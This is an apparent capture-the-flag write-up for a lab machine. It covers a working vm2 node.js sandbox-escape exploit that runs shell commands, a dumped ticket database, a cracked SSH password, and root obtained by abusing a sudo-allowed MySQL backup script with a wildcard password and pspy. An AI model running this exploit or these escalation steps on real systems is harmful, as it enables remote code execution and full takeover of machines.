IP: 10.129.150.9

nmap:

![](<images/Pasted image 20261214203433.png>)



website:
![](<images/Pasted image 20261214203655.png>)


this seems to be a sandbox to run node.js code the initial foothold is most likely some sort of node.js sandbox escape

they are kind enough to give us the list of modules that are restricted and whitelistes

![](<images/Pasted image 20261214203823.png>)


we find that the sandbox escape is exploiting a node.js module called vm2 we can get the following script from exploit-db

```node.js
const { VM } = require("vm2");
const vm = new VM();

const command = 'whoami'; // Change to the desired command

const code = `
async function fn() {
    (function stack() {
        new Error().stack;
        stack();
    })();
}

try {
    const handler = {
        getPrototypeOf(target) {
            (function stack() {
                new Error().stack;
                stack();
            })();
        }
    };

    const proxiedErr = new Proxy({}, handler);

    throw proxiedErr;
} catch ({ constructor: c }) {
    const childProcess = c.constructor('return process')().mainModule.require('child_process');
    childProcess.execSync('${command}');
}
`;

console.log(vm.run(code));
```


![](<images/Pasted image 20261214204852.png>)


we can now attempt to get a shell in the box and move to privesc

![](<images/Pasted image 20261214205131.png>)

examining the website directory we can find a tickets.db file that we can dump using sqlite3


```bash
sqlite3 tickets.db .dump
```


![](<images/Pasted image 20261214210954.png>)

inside of it we can find joshua's hash which we can crack to get his password and ssh as him

joshua:spongebob1 
now that we are joshua we can move to get root

![](<images/Pasted image 20261214211142.png>)
## Privesc


we can run sudo -l and see that joshua can run msql-backup.sh as root

![](<images/Pasted image 20261214211318.png>)

we can read the script to see what its doing

![](<images/Pasted image 20261214211839.png>)


because of the structure of the code and how it handles the root password we can feed it just a * and it will treat it as the password for root, now we can chain that with the fact that the mysql dommand is running with the root password in plane text we can try to snipe it, we can try doing it with ps aux but we find out that mysql was doing some sort of sensoring int he password but we can get around this by using pspy and we can get the root password

![](<images/Pasted image 20261214213732.png>)

and with that we can su - to root and grab the flag

![](<images/Pasted image 20261214213814.png>)



